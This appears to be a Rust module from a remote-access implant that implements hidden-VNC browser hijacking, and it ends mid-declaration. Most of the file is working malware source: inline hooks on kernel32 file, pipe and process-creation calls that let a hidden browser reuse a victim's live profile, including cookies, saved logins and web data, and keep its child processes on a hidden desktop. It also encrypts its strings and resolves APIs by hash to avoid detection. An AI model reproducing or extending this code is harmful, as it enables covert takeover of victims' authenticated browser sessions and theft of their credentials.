// src/agent/hvnc_hook.rs
//
// BLUF: MinHook-style user-mode API hooks in pure Rust. They redirect a
// hidden browser's file and pipe access so it can reuse the victim's live
// profile without singleton-lock collisions, and they keep browser child
// processes on the hidden desktop.
//
// Two layers:
// 1. Pure engine (every target): x86-64 instruction length decoder,
// trampoline planner, jump encoders, redirect policy. Host-tested.
// 2. Windows runtime: in-process inline hooks on kernel32!CreateFileW,
// kernel32!CreateNamedPipeW and kernel32!CreateProcessW, installed
// with VirtualAlloc/VirtualProtect/FlushInstructionCache.
//
// KNOWN LIMITATION (design decision, documented in docs/hvnc.md):
// The hooks run IN-PROCESS. There is no embedded hook DLL: a separate
// signed DLL artifact cannot be produced by this build, and an unsigned
// reflective DLL adds detection surface for no gain. The supported
// deployment is: migrate/inject the agent into the browser process with
// the existing injection paths (proc:inject / migrate:*), then task
// `hvnc:hook_install`. Guardrail: install refuses to run unless the
// current process image is a configured browser target, unless the
// operator passes force=true.
//
// The decoder is intentionally a SUBSET: it knows the instruction shapes
// found in Windows system-DLL prologues and FAILS CLOSED on anything
// else. A failed decode means "do not hook", never "guess a length".

use crate::strcrypt_rt;
use strcrypt::aes_str;
use base64::{Engine as _, engine::general_purpose::STANDARD as BASE64};

// ── x86-64 instruction length decoder (pure) ───────────────────────────

/// Decode result for one instruction.
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct InsnInfo {
    /// Total instruction length in bytes, prefixes included.
    pub len: usize,
    /// True when the instruction uses RIP-relative addressing
    /// (ModRM mod=00 rm=101). Such instructions cannot be copied verbatim
    /// into a trampoline at a different address.
    pub rip_relative: bool,
    /// True for relative branches/calls (E8/E9/EB/Jcc/loop). Same
    /// trampoline restriction.
    pub rel_branch: bool,
}

/// Bytes consumed by ModRM + SIB + displacement starting at index `i`.
/// Returns (len, rip_relative).
fn modrm_tail(code: &[u8], i: usize) -> Option<(usize, bool)> {
    let m = *code.get(i)?;
    let md = m >> 6;
    let rm = m & 7;
    if md == 3 {
        return Some((1, false)); // register direct
    }
    let mut len = 1usize;
    let mut rip = false;
    if rm == 4 {
        // SIB byte follows.
        let sib = *code.get(i + 1)?;
        len += 1;
        if md == 0 && (sib & 7) == 5 {
            len += 4; // SIB with no base: disp32
        }
    } else if md == 0 && rm == 5 {
        len += 4;
        rip = true; // [rip + disp32]
    }
    match md {
        1 => len += 1, // disp8
        2 => len += 4, // disp32
        _ => {}
    }
    Some((len, rip))
}

/// Decode the length of the x86-64 instruction at the start of `code`.
/// Returns None for anything outside the known subset (fail closed).
pub fn x64_insn_info(code: &[u8]) -> Option<InsnInfo> {
    let mut i = 0usize;
    let mut rex_w = false;
    let mut op66 = false;
    // Legacy + REX prefixes.
    loop {
        let b = *code.get(i)?;
        match b {
            0xF0 | 0xF2 | 0xF3 | 0x26 | 0x2E | 0x36 | 0x3E | 0x64 | 0x65 => i += 1,
            0x66 => {
                op66 = true;
                i += 1;
            }
            0x40..=0x4F => {
                rex_w = b & 0x08 != 0;
                i += 1;
            }
            _ => break,
        }
    }
    let op = *code.get(i)?;
    let imm32_size = if op66 { 2usize } else { 4usize };

    let info = |len: usize| Some(InsnInfo { len, rip_relative: false, rel_branch: false });
    let branch = |len: usize| Some(InsnInfo { len, rip_relative: false, rel_branch: true });

    // ModRM-based single-byte opcode: total = prefix+opcode+modrm_tail+imm.
    let with_modrm = |imm: usize| -> Option<InsnInfo> {
        let (mlen, rip) = modrm_tail(code, i + 1)?;
        Some(InsnInfo { len: i + 1 + mlen + imm, rip_relative: rip, rel_branch: false })
    };

    match op {
        // ── Two-byte opcodes ───────────────────────────────────────────
        0x0F => {
            let op2 = *code.get(i + 1)?;
            match op2 {
                // Jcc rel32
                0x80..=0x8F => branch(i + 6),
                // endbr64 (F3 0F 1E FA) / endbr32 (F3 0F 1E FB); other
                // 0F 1E forms are ModRM NOP hints.
                0x1E => {
                    let m = *code.get(i + 2)?;
                    if m == 0xFA || m == 0xFB {
                        // 0F at i, 1E at i+1, FA at i+2 -> total i + 3.
                        info(i + 3)
                    } else {
                        let (mlen, rip) = modrm_tail(code, i + 2)?;
                        Some(InsnInfo { len: i + 2 + mlen, rip_relative: rip, rel_branch: false })
                    }
                }
                // ModRM, no immediate: nop hints, cmov, movzx/movsx, imul,
                // cmpxchg, xadd, setcc, bswap-ext group, etc.
                0x1F | 0x44..=0x4F | 0xAF | 0xB0 | 0xB1 | 0xB6 | 0xB7 | 0xBE | 0xBF
                | 0xC0 | 0xC1 | 0x90..=0x9F => {
                    let (mlen, rip) = modrm_tail(code, i + 2)?;
                    Some(InsnInfo { len: i + 2 + mlen, rip_relative: rip, rel_branch: false })
                }
                // ModRM + imm8 (bit-test group)
                0xBA => {
                    let (mlen, rip) = modrm_tail(code, i + 2)?;
                    Some(InsnInfo { len: i + 2 + mlen + 1, rip_relative: rip, rel_branch: false })
                }
                // No ModRM, no immediate.
                0x05 | 0x0B | 0x31 | 0xA2 => info(i + 2),
                _ => None,
            }
        }

        // ── Relative control flow ──────────────────────────────────────
        0xE8 | 0xE9 => branch(i + 5),
        0xEB => branch(i + 2),
        0x70..=0x7F | 0xE0..=0xE3 => branch(i + 2),

        // ── No ModRM, no immediate ─────────────────────────────────────
        0x50..=0x5F // push/pop r
        | 0x90 | 0xCC | 0xC3 | 0xC9 // nop, int3, ret, leave
        | 0x9C | 0x9D // pushf/popf
        | 0xF8..=0xFD // clc/stc/cli/sti/cld/std
        | 0xA4..=0xA7 // movs/cmps
        | 0xAA..=0xAF /* stos/lods/scas */ => info(i + 1),

        // ── Immediate only ─────────────────────────────────────────────
        0xA8 => info(i + 2),                     // test al, imm8
        0xA9 => info(i + 1 + imm32_size),        // test e/rax, imm
        0x68 => info(i + 1 + imm32_size),        // push imm
        0x6A => info(i + 2),                     // push imm8
        0xC2 | 0xCA => info(i + 3),              // ret imm16
        0xB0..=0xB7 => info(i + 2),              // mov r8, imm8
        0xB8..=0xBF => {
            // mov r, imm: imm64 with REX.W, else imm32 (imm16 with 0x66).
            let imm = if rex_w { 8 } else { imm32_size };
            info(i + 1 + imm)
        }
        // moffs moves: 8-byte absolute address in 64-bit mode.
        0xA0..=0xA3 => info(i + 9),

        // ── ModRM, immediate ───────────────────────────────────────────
        0x80 | 0x83 | 0xC0 | 0xC1 | 0xC6 => with_modrm(1),
        0x81 | 0xC7 => with_modrm(imm32_size),
        0x69 => with_modrm(imm32_size),          // imul r, r/m, imm
        0x6B => with_modrm(1),
        0xF6 => {
            // test r/m8, imm8 only for /0 and /1; other F6 forms have none.
            let m = *code.get(i + 1)?;
            let reg = (m >> 3) & 7;
            with_modrm(if reg <= 1 { 1 } else { 0 })
        }
        0xF7 => {
            let m = *code.get(i + 1)?;
            let reg = (m >> 3) & 7;
            with_modrm(if reg <= 1 { imm32_size } else { 0 })
        }

        // ── ModRM, no immediate ────────────────────────────────────────
        0x00..=0x03 | 0x08..=0x0B | 0x10..=0x13 | 0x18..=0x1B | 0x20..=0x23
        | 0x28..=0x2B | 0x30..=0x33 | 0x38..=0x3B | 0x63 | 0x84..=0x87
        | 0x88..=0x8B | 0x8D | 0x8F | 0xD0..=0xD3 | 0xFE | 0xFF => with_modrm(0),

        _ => None, // fail closed on everything else
    }
}

/// Convenience wrapper: length only.
pub fn x64_insn_len(code: &[u8]) -> Option<usize> {
    x64_insn_info(code).map(|i| i.len)
}

// ── Trampoline planning (pure) ─────────────────────────────────────────

/// Bytes stolen from the target prologue must cover the 14-byte absolute
/// jump we write over them.
pub const JMP_ABS64_LEN: usize = 14;

/// Plan a trampoline over `code` (bytes at the hook target): accumulate
/// whole instructions until at least `need` bytes are covered. Fails
/// closed on undecodable instructions and on instructions that cannot be
/// relocated verbatim (RIP-relative, relative branches). Returns the
/// stolen byte count.
pub fn plan_trampoline(code: &[u8], need: usize) -> Option<usize> {
    let mut off = 0usize;
    while off < need {
        let info = x64_insn_info(code.get(off..)?)?;
        if info.rip_relative || info.rel_branch {
            return None;
        }
        if info.len == 0 || info.len > 15 {
            return None;
        }
        off += info.len;
        if off > 64 {
            return None; // sanity bound
        }
    }
    Some(off)
}

/// Absolute indirect jump: FF 25 00000000 <8-byte target>. Position
/// independent; works for any trampoline/detour distance.
pub fn encode_jmp_abs64(target: u64) -> [u8; JMP_ABS64_LEN] {
    let mut out = [0u8; JMP_ABS64_LEN];
    out[0] = 0xFF;
    out[1] = 0x25;
    out[6..].copy_from_slice(&target.to_le_bytes());
    out
}

/// Near relative jump E9 <disp32>. None when out of range.
pub fn encode_jmp_rel32(from: u64, to: u64) -> Option<[u8; 5]> {
    let disp = to as i128 - from as i128 - 5;
    if disp < i32::MIN as i128 || disp > i32::MAX as i128 {
        return None;
    }
    let mut out = [0u8; 5];
    out[0] = 0xE9;
    out[1..].copy_from_slice(&(disp as i32).to_le_bytes());
    Some(out)
}

// ── Redirect policy (pure) ─────────────────────────────────────────────

/// Browser profile file names redirected from the live profile to the
/// HVNC clone (Medusa payload.singleton_objects + credentials_targets).
pub const SINGLETON_OBJECTS: [&str; 3] = ["singletonlock", "singletoncookie", "singletonsocket"];
pub const CREDENTIAL_TARGETS: [&str; 8] = [
    "cookies",
    "login data",
    "preferences",
    "secure preferences",
    "web data",
    "local state",
    "parent.lock",
    "logins.json",
];

/// Where a file open inside the victim profile is redirected to.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct RedirectPolicy {
    /// Victim's live profile root, e.g. ...\Google\Chrome\User Data.
    pub orig_root: String,
    /// HVNC clone profile root, e.g. ...\User Data\ChromeHvncData.
    pub copy_root: String,
    /// Singleton pipe prefix the browser uses, e.g. "chrome" matches
    /// \\.\pipe\chrome.<pid>.* and \\.\pipe\chrome_singleton*.
    pub pipe_from: String,
    /// Replacement pipe prefix on the hidden desktop session.
    pub pipe_to: String,
}

fn lower_slashes(p: &str) -> String {
    p.replace('/', "\\").to_ascii_lowercase()
}

/// Basename of a Windows path (after the final backslash).
pub fn path_basename(p: &str) -> &str {
    p.rsplit(['\\', '/']).next().unwrap_or(p)
}

/// If `path` opens a singleton or credential file under the live profile
/// root, return the same relative path under the clone root. Else None.
/// Case-insensitive, slash-shape agnostic.
pub fn redirect_file_path(policy: &RedirectPolicy, path: &str) -> Option<String> {
    let p = lower_norm(path);
    let root = lower_norm(&policy.orig_root);
    let rel = p.strip_prefix(&root)?;
    let rel = rel.trim_start_matches('\\');
    if rel.is_empty() || rel.contains("..") {
        return None;
    }
    let base = path_basename(rel);
    let hit = SINGLETON_OBJECTS.contains(&base) || CREDENTIAL_TARGETS.contains(&base);
    if !hit {
        return None;
    }
    Some(format!("{}\\{}", policy.copy_root.trim_end_matches(['\\', '/']), rel))
}

fn lower_norm(p: &str) -> String {
    lower_slashes(p).trim_end_matches('\\').to_string()
}

/// Redirect browser singleton pipe names: \\.\pipe\<pipe_from>... becomes
/// \\.\pipe\<pipe_to>... so the hidden browser does not collide with the
/// visible browser's singleton pipes. Returns None for unrelated pipes.
pub fn redirect_pipe_path(policy: &RedirectPolicy, name: &str) -> Option<String> {
    let p = lower_slashes(name);
    let from = lower_slashes(&policy.pipe_from);
    let prefix = format!(r"\\.\pipe\{}", from);
    let rest = p.strip_prefix(&prefix)?;
    // Prefix must end at a name boundary: ".", "_", "-" or end of string.
    match rest.chars().next() {
        None => {}
        Some(c) if c == '.' || c == '_' || c == '-' => {}
        _ => return None,
    }
    // Pipe names are case-insensitive on Windows (NPFS default), so the
    // lowercased tail is safe to reuse.
    Some(format!(r"\\.\pipe\{}{}", policy.pipe_to, rest))
}

// ── Hook configuration (server -> agent, positional JSON array) ────────
//
// [ force, [target exes], desktop, orig_root, copy_root, pipe_from,
// pipe_to ]

#[derive(Debug, Clone, PartialEq, Eq)]
pub struct HookConfig {
    /// Bypass the browser-image guardrail. Operator-signed decision.
    pub force: bool,
    /// Process image basenames (lowercase) the hook may install into.
    pub target_exes: Vec<String>,
    /// Hidden desktop name for the CreateProcessW relaunch.
    pub desktop: String,
    pub policy: RedirectPolicy,
}

impl HookConfig {
    pub fn to_wire_json(&self) -> serde_json::Value {
        serde_json::json!([
            self.force,
            self.target_exes,
            self.desktop,
            self.policy.orig_root,
            self.policy.copy_root,
            self.policy.pipe_from,
            self.policy.pipe_to,
        ])
    }

    pub fn from_wire_json(v: &serde_json::Value) -> Result<Self, String> {
        let arr = v.as_array().ok_or_else(|| aes_str!("hook config must be a JSON array"))?;
        let get = |i: usize| arr.get(i).cloned().unwrap_or(serde_json::Value::Null);
        let str_at = |i: usize| get(i).as_str().unwrap_or("").to_string();
        let targets = get(1)
            .as_array()
            .map(|a| {
                a.iter()
                    .filter_map(|t| t.as_str().map(|s| s.to_ascii_lowercase()))
                    .collect::<Vec<_>>()
            })
            .unwrap_or_default();
        Ok(Self {
            force: get(0).as_bool().unwrap_or(false),
            target_exes: targets,
            desktop: str_at(2),
            policy: RedirectPolicy {
                orig_root: str_at(3),
                copy_root: str_at(4),
                pipe_from: str_at(5),
                pipe_to: str_at(6),
            },
        })
    }

    /// Guardrail: the hook may install only into a configured browser
    /// process image, or anywhere when force is set. Pure so the RBAC-style
    /// matrix is host-testable.
    pub fn permits_process(&self, image_basename: &str) -> bool {
        if self.force {
            return true;
        }
        let img = image_basename.to_ascii_lowercase();
        self.target_exes.iter().any(|t| *t == img)
    }
}

/// Parse `hvnc:hook_install` arguments (base64 JSON or raw JSON in tests).
pub fn parse_hook_config(args: &str) -> Result<HookConfig, String> {
    let trimmed = args.trim();
    let json_text = if trimmed.starts_with('[') {
        trimmed.to_string()
    } else {
        let bytes = BASE64
            .decode(trimmed)
            .map_err(|_| aes_str!("hvnc:hook_install args are neither base64 nor JSON"))?;
        String::from_utf8(bytes).map_err(|_| aes_str!("hvnc:hook_install args are not UTF-8"))?
    };
    let value: serde_json::Value =
        serde_json::from_str(&json_text).map_err(|_| aes_str!("hvnc:hook_install args are not JSON"))?;
    let cfg = HookConfig::from_wire_json(&value)?;
    if cfg.policy.orig_root.is_empty() || cfg.policy.copy_root.is_empty() {
        return Err(aes_str!("hook config needs orig_root and copy_root"));
    }
    Ok(cfg)
}

// ── Windows runtime (inline hooks) ─────────────────────────────────────

#[cfg(target_os = "windows")]
pub mod win {
    use super::*;
    use crate::agent::injection::win_resolve::{fnv1a_32, resolve_ptr};
    // aes_str! expands to a relative `strcrypt_rt::decrypt` path; both
    // imports must be in scope in THIS module (parent uses are private).
    use crate::strcrypt_rt;
    use strcrypt::aes_str;
    use std::ffi::c_void;
    use std::sync::Mutex;
    use std::sync::atomic::{AtomicUsize, Ordering};

    type HANDLE = *mut c_void;

    const MEM_COMMIT: u32 = 0x1000;
    const MEM_RESERVE: u32 = 0x2000;
    const MEM_RELEASE: u32 = 0x8000;
    const PAGE_EXECUTE_READWRITE: u32 = 0x40;

    #[repr(C)]
    struct STARTUPINFOW {
        cb: u32,
        lp_reserved: *mut u16,
        lp_desktop: *mut u16,
        lp_title: *mut u16,
        dw_x: u32,
        dw_y: u32,
        dw_x_size: u32,
        dw_y_size: u32,
        dw_x_count_chars: u32,
        dw_y_count_chars: u32,
        dw_fill_attribute: u32,
        dw_flags: u32,
        w_show_window: u16,
        cb_reserved2: u16,
        lp_reserved2: *mut u8,
        h_std_input: HANDLE,
        h_std_output: HANDLE,
        h_std_error: HANDLE,
    }

    #[repr(C)]
    struct PROCESS_INFORMATION {
        h_process: HANDLE,
        h_thread: HANDLE,
        dw_process_id: u32,
        dw_thread_id: u32,
    }

    type FnVirtualAlloc = unsafe extern "system" fn(*mut c_void, usize, u32, u32) -> *mut c_void;
    type FnVirtualFree = unsafe extern "system" fn(*mut c_void, usize, u32) -> i32;
    type FnVirtualProtect = unsafe extern "system" fn(*mut c_void, usize, u32, *mut u32) -> i32;
    type FnFlushInstructionCache =
        unsafe extern "system" fn(HANDLE, *const c_void, usize) -> i32;
    type FnGetCurrentProcess = unsafe extern "system" fn() -> HANDLE;
    type FnGetModuleFileNameW = unsafe extern "system" fn(*mut c_void, *mut u16, u32) -> u32;

    type FnCreateFileW = unsafe extern "system" fn(
        *const u16, u32, u32, *mut c_void, u32, u32, HANDLE,
    ) -> HANDLE;
    type FnCreateNamedPipeW = unsafe extern "system" fn(
        *const u16, u32, u32, u32, u32, u32, u32, *mut c_void,
    ) -> HANDLE;
    type FnCreateProcessW = unsafe extern "system" fn(
        *const u16, *mut u16, *mut c_void, *mut c_void, i32, u32,
        *mut c_void, *const u16, *const STARTUPINFOW, *mut PROCESS_INFORMATION,
    ) -> i32;

    fn to_wide(s: &str) -> Vec<u16> {
        s.encode_utf16().chain(std::iter::once(0)).collect()
    }

    fn wide_to_string(p: *const u16) -> String {
        if p.is_null() {
            return String::new();
        }
        let mut len = 0usize;
        unsafe {
            while *p.add(len) != 0 {
                len += 1;
                if len > 32768 {
                    return String::new(); // corrupted pointer guard
                }
            }
            String::from_utf16_lossy(std::slice::from_raw_parts(p, len))
        }
    }

    /// One installed inline hook.
    pub struct InlineHook {
        pub name: &'static str,
        pub target: usize,
        pub trampoline: usize,
        pub stolen: Vec<u8>,
    }

    pub struct HookState {
        pub hooks: Vec<InlineHook>,
        pub config: HookConfig,
    }

    static STATE: Mutex<Option<HookState>> = Mutex::new(None);

    static TRAMP_CREATE_FILE_W: AtomicUsize = AtomicUsize::new(0);
    static TRAMP_CREATE_NAMED_PIPE_W: AtomicUsize = AtomicUsize::new(0);
    static TRAMP_CREATE_PROCESS_W: AtomicUsize = AtomicUsize::new(0);

    /// Install one inline hook: build a trampoline holding the stolen
    /// prologue plus a jump back, then overwrite the target prologue with
    /// an absolute jump to `detour`. Fail-closed: any decode/protect
    /// failure leaves the target untouched and returns Err.
    unsafe fn install_inline(
        target: usize,
        detour: usize,
        name: &'static str,
    ) -> Result<InlineHook, String> {
        let valloc = resolve_typed::<FnVirtualAlloc>(b"kernel32.dll\0", b"VirtualAlloc")
            .ok_or_else(|| aes_str!("VirtualAlloc unresolved"))?;
        let vprotect = resolve_typed::<FnVirtualProtect>(b"kernel32.dll\0", b"VirtualProtect")
            .ok_or_else(|| aes_str!("VirtualProtect unresolved"))?;
        let flush = resolve_typed::<FnFlushInstructionCache>(b"kernel32.dll\0", b"FlushInstructionCache")
            .ok_or_else(|| aes_str!("FlushInstructionCache unresolved"))?;
        let curproc = resolve_typed::<FnGetCurrentProcess>(b"kernel32.dll\0", b"GetCurrentProcess")
            .ok_or_else(|| aes_str!("GetCurrentProcess unresolved"))?;

        let prologue = std::slice::from_raw_parts(target as *const u8, 32);
        let stolen_len = plan_trampoline(prologue, JMP_ABS64_LEN)
            .ok_or_else(|| format!("{}: {}", aes_str!("unsupported prologue, hook refused for"), name))?;
        let stolen = prologue[..stolen_len].to_vec();

        // Trampoline: stolen bytes + jmp back to target+stolen_len.
        let tramp = valloc(std::ptr::null_mut(), 4096, MEM_COMMIT | MEM_RESERVE, PAGE_EXECUTE_READWRITE);
        if tramp.is_null() {
            return Err(aes_str!("trampoline VirtualAlloc failed"));
        }
        std::ptr::copy_nonoverlapping(stolen.as_ptr(), tramp as *mut u8, stolen_len);
        let back = encode_jmp_abs64((target + stolen_len) as u64);
        std::ptr::copy_nonoverlapping(back.as_ptr(), (tramp as *mut u8).add(stolen_len), JMP_ABS64_LEN);
        let _ = flush(curproc(), tramp, stolen_len + JMP_ABS64_LEN);

        // Patch the target. Patch length is rounded up to the stolen
        // length and padded with INT3 so no partial instruction remains.
        let mut old_protect: u32 = 0;
        if vprotect(target as *mut c_void, stolen_len, PAGE_EXECUTE_READWRITE, &mut old_protect) == 0 {
            let _ = resolve_typed::<FnVirtualFree>(b"kernel32.dll\0", b"VirtualFree")
                .map(|vf| vf(tramp, 0, MEM_RELEASE));
            return Err(aes_str!("VirtualProtect failed on hook target"));
        }
        let patch = encode_jmp_abs64(detour as u64);
        std::ptr::copy_nonoverlapping(patch.as_ptr(), target as *mut u8, JMP_ABS64_LEN);
        for k in JMP_ABS64_LEN..stolen_len {
            *(target as *mut u8).add(k) = 0xCC;
        }
        let _ = flush(curproc(), target as *const c_void, stolen_len);
        let mut junk: u32 = 0;
        let _ = vprotect(target as *mut c_void, stolen_len, old_protect, &mut junk);

        Ok(InlineHook { name, target, trampoline: tramp as usize, stolen })
    }

    fn resolve_typed<T>(module: &'static [u8], name: &[u8]) -> Option<T> {
        let p = resolve_ptr(module, fnv1a_32(name));
        if p == 0 {
            None
        } else {
            Some(unsafe { std::mem::transmute_copy(&p) })
        }
    }

    /// Read the active policy, if hooks are installed.
    fn policy() -> Option<RedirectPolicy> {
        STATE.lock().ok()?.as_ref().map(|s| s.config.policy.clone())
    }

    fn desktop_name() -> Option<String> {
        STATE.lock().ok()?.as_ref().map(|s| s.config.desktop.clone())
    }

    // ── Detours ────────────────────────────────────────────────────────

    /// CreateFileW: redirect singleton/credential opens under the live
    /// profile to the HVNC clone profile.
    unsafe extern "system" fn create_file_w_detour(
        name: *const u16,
        access: u32,
        share: u32,
        sa: *mut c_void,
        disp: u32,
        flags: u32,
        tmpl: HANDLE,
    ) -> HANDLE {
        // A zero trampoline means the hooks were torn down while a thread
        // was mid-detour - fail the call (INVALID_HANDLE_VALUE) instead of
        // jumping to address 0.
        let tramp = TRAMP_CREATE_FILE_W.load(Ordering::SeqCst);
        if tramp == 0 {
            return -1isize as HANDLE;
        }
        let orig: FnCreateFileW = std::mem::transmute(tramp);
        if !name.is_null() {
            if let Some(pol) = policy() {
                let path = wide_to_string(name);
                if let Some(redir) = redirect_file_path(&pol, &path) {
                    let wide = to_wide(&redir);
                    return orig(wide.as_ptr(), access, share, sa, disp, flags, tmpl);
                }
            }
        }
        orig(name, access, share, sa, disp, flags, tmpl)
    }

    /// CreateNamedPipeW: rewrite the browser singleton pipe prefix so the
    /// hidden browser does not collide with the visible instance.
    unsafe extern "system" fn create_named_pipe_w_detour(
        name: *const u16,
        open_mode: u32,
        pipe_mode: u32,
        max_instances: u32,
        out_size: u32,
        in_size: u32,
        timeout: u32,
        sa: *mut c_void,
    ) -> HANDLE {
        // Zero trampoline: teardown raced this call - fail it
        // (INVALID_HANDLE_VALUE) instead of jumping to address 0.
        let tramp = TRAMP_CREATE_NAMED_PIPE_W.load(Ordering::SeqCst);
        if tramp == 0 {
            return -1isize as HANDLE;
        }
        let orig: FnCreateNamedPipeW =
            std::mem::transmute(tramp);
        if !name.is_null() {
            if let Some(pol) = policy() {
                let pipe = wide_to_string(name);
                if let Some(redir) = redirect_pipe_path(&pol, &pipe) {
                    let wide = to_wide(&redir);
                    return orig(wide.as_ptr(), open_mode, pipe_mode, max_instances, out_size, in_size, timeout, sa);
                }
            }
        }
        orig(name, open_mode, pipe_mode, max_instances, out_size, in_size, timeout, sa)
    }

    /// CreateProcessW: keep browser children on the hidden desktop and
    /// pass the original profile via the relaunch marker, so renderers and
    /// GPU/utility processes never escape to the visible desktop.
    unsafe extern "system" fn create_process_w_detour(
        app: *const u16,
        cmd: *mut u16,
        psa: *mut c_void,
        tsa: *mut c_void,
        inherit: i32,
        flags: u32,
        env: *mut c_void,
        cwd: *const u16,
        si: *const STARTUPINFOW,
        pi: *mut PROCESS_INFORMATION,
    ) -> i32 {
        // Zero trampoline: teardown raced this call - fail it (FALSE)
        // instead of jumping to address 0.
        let tramp = TRAMP_CREATE_PROCESS_W.load(Ordering::SeqCst);
        if tramp == 0 {
            return 0;
        }
        let orig: FnCreateProcessW = std::mem::transmute(tramp);

        // Copy STARTUPINFO and force the hidden desktop.
        let mut si_copy: STARTUPINFOW = if si.is_null() {
            let mut s: STARTUPINFOW = std::mem::zeroed();
            s.cb = std::mem::size_of::<STARTUPINFOW>() as u32;
            s
        } else {
            std::ptr::read(si)
        };
        let desk_wide = desktop_name().map(|d| to_wide(&format!("Winsta0\\{}", d)));
        if let Some(d) = &desk_wide {
            si_copy.lp_desktop = d.as_ptr() as *mut u16;
        }

        // Append the containment switches to the child command line.
        let mut cmd_copy: Option<Vec<u16>> = None;
        if !cmd.is_null() {
            let line = wide_to_string(cmd);
            if line.to_ascii_lowercase().contains("--type=") {
                // Browser helper process: force software rendering and tag
                // the original profile path for the hook policy.
                let orig_root = policy().map(|p| p.orig_root).unwrap_or_default();
                let new_line = format!(
                    "{} --disable-gpu --hvnc-orig=\"{}\"",
                    line.trim_end_matches(char::from(0)),
                    orig_root
                );
                cmd_copy = Some(to_wide(&new_line));
            }
        }
        let cmd_ptr = match &cmd_copy {
            Some(c) => c.as_ptr() as *mut u16,
            None => cmd,
        };
        orig(app, cmd_ptr, psa, tsa, inherit, flags, env, cwd, &si_copy, pi)
    }

    // ── Public install/remove ──────────────────────────────────────────

    /// Basename of the current process image, lowercased ("" on failure).
    fn current_image_basename() -> String {
        unsafe {
            let f = match resolve_typed::<FnGetModuleFileNameW>(b"kernel32.dll\0", b"GetModuleFileNameW") {
                Some(f) => f,
                None => return String::new(),
            };
            let mut buf = [0u16; 260];
            let n = f(std::ptr::null_mut(), buf.as_mut_ptr(), buf.len() as u32);
            if n == 0 {
                return String::new();
            }
            let full = String::from_utf16_lossy(&buf[..n as usize]);
            super::path_basename(&full).to_ascii_lowercase()
        }
    }

    /// Install the CreateFileW/CreateNamedPipeW/CreateProcessW hook set.
    /// Guardrail: refuses outside a configured browser image unless
    /// config.force is set (operator-signed decision via the tasking
    /// channel). Partial installs roll back: a browser with only some
    /// hooks escapes containment, so all-or-nothing is the safe default.
    pub fn install(config: HookConfig) -> Result<String, String> {
        let image = current_image_basename();
        if !config.permits_process(&image) {
            return Err(format!(
                "{}: '{}' {}",
                aes_str!("hook install refused: current process"),
                image,
                aes_str!("is not a configured browser target (set force=true to override)")
            ));
        }
        let mut guard = STATE.lock().map_err(|_| aes_str!("hook state lock poisoned"))?;
        if guard.is_some() {
            return Err(aes_str!("hooks already installed (hvnc:hook_remove first)"));
        }

        let k32 = b"kernel32.dll\0";
        let targets: [(&'static str, &[u8], usize); 3] = [
            ("CreateFileW", b"CreateFileW", create_file_w_detour as usize),
            ("CreateNamedPipeW", b"CreateNamedPipeW", create_named_pipe_w_detour as usize),
            ("CreateProcessW", b"CreateProcessW", create_process_w_detour as usize),
        ];

        let mut hooks: Vec<InlineHook> = Vec::new();
        let mut result: Result<(), String> = Ok(());
        for (name, export, detour) in targets {
            let target = resolve_ptr(k32, fnv1a_32(export));
            if target == 0 {
                result = Err(format!("{}: {}", aes_str!("hook target unresolved"), name));
                break;
            }
            match unsafe { install_inline(target, detour, name) } {
                Ok(h) => {
                    match name {
                        "CreateFileW" => TRAMP_CREATE_FILE_W.store(h.trampoline, Ordering::SeqCst),
                        "CreateNamedPipeW" => TRAMP_CREATE_NAMED_PIPE_W.store(h.trampoline, Ordering::SeqCst),
                        "CreateProcessW" => TRAMP_CREATE_PROCESS_W.store(h.trampoline, Ordering::SeqCst),
                        _ => {}
                    }
                    hooks.push(h);
                }
                Err(e) => {
                    result = Err(e);
                    break;
                }
            }
        }
        if let Err(e) = result {
            // Roll back whatever was installed.
            for h in hooks.drain(..) {
                let _ = unsafe { uninstall_inline(&h) };
            }
            return Err(e);
        }

        let names: Vec<&str> = hooks.iter().map(|h| h.name).collect();
        *guard = Some(HookState { hooks, config });
        Ok(format!("{}: {}", aes_str!("hooks installed"), names.join(", ")))
    }

    unsafe fn uninstall_inline(h: &InlineHook) -> Result<(), String> {
        let vprotect = resolve_typed::<FnVirtualProtect>(b"kernel32.dll\0", b"VirtualProtect")
            .ok_or_else(|| aes_str!("VirtualProtect unresolved"))?;
        let vfree = resolve_typed::<FnVirtualFree>(b"kernel32.dll\0", b"VirtualFree")
            .ok_or_else(|| aes_str!("VirtualFree unresolved"))?;
        let flush = resolve_typed::<FnFlushInstructionCache>(b"kernel32.dll\0", b"FlushInstructionCache")
            .ok_or_else(|| aes_str!("FlushInstructionCache unresolved"))?;
        let curproc = resolve_typed::<FnGetCurrentProcess>(b"kernel32.dll\0", b"GetCurrentProcess")
            .ok_or_else(|| aes_str!("GetCurrentProcess unresolved"))?;

        let mut old: u32 = 0;
        if vprotect(h.target as *mut c_void, h.stolen.len(), PAGE_EXECUTE_READWRITE, &mut old) == 0 {
            return Err(aes_str!("VirtualProtect failed during hook remove"));
        }
        std::ptr::copy_nonoverlapping(h.stolen.as_ptr(), h.target as *mut u8, h.stolen.len());
        let _ = flush(curproc(), h.target as *const c_void, h.stolen.len());
        let _ = vprotect(h.target as *mut c_void, h.stolen.len(), old, &mut old);
        let _ = vfree(h.trampoline as *mut c_void, 0, MEM_RELEASE);
        Ok(())
    }

    /// Remove all installed hooks and restore the original prologues.
    pub fn remove() -> Result<String, String> {
        let mut guard = STATE.lock().map_err(|_| aes_str!("hook state lock poisoned"))?;
        let Some(mut state) = guard.take() else {
            return Err(aes_str!("no hooks installed"));
        };
        let mut failures = 0u32;
        for h in state.hooks.drain(..).rev() {
            if unsafe { uninstall_inline(&h) }.is_err() {
                failures += 1;
            }
        }
        TRAMP_CREATE_FILE_W.store(0, Ordering::SeqCst);
        TRAMP_CREATE_NAMED_PIPE_W.store(0, Ordering::SeqCst);
        TRAMP_CREATE_PROCESS_W.store(0, Ordering::SeqCst);
        if failures > 0 {
            return Err(format!("{}: {}", aes_str!("hook remove had failures"), failures));
        }
        Ok(aes_str!("hooks removed"))
    }
}

// ── Non-Windows stubs ──────────────────────────────────────────────────

#[cfg(not(target_os = "windows"))]
pub fn install(_config: HookConfig) -> Result<String, String> {
    Err(aes_str!("HVNC hooks are Windows-only"))
}

#[cfg(not(target_os = "windows"))]
pub fn remove() -> Result<String, String> {
    Err(aes_str!("HVNC hooks are Windows-only"))
}

/// Public entry points (Windows builds forward to the `win` module).
#[cfg(target_os = "windows")]
pub fn install(config: HookConfig) -> Result<String, String> {
    win::install(config)
}

#[cfg(target_os = "windows")]
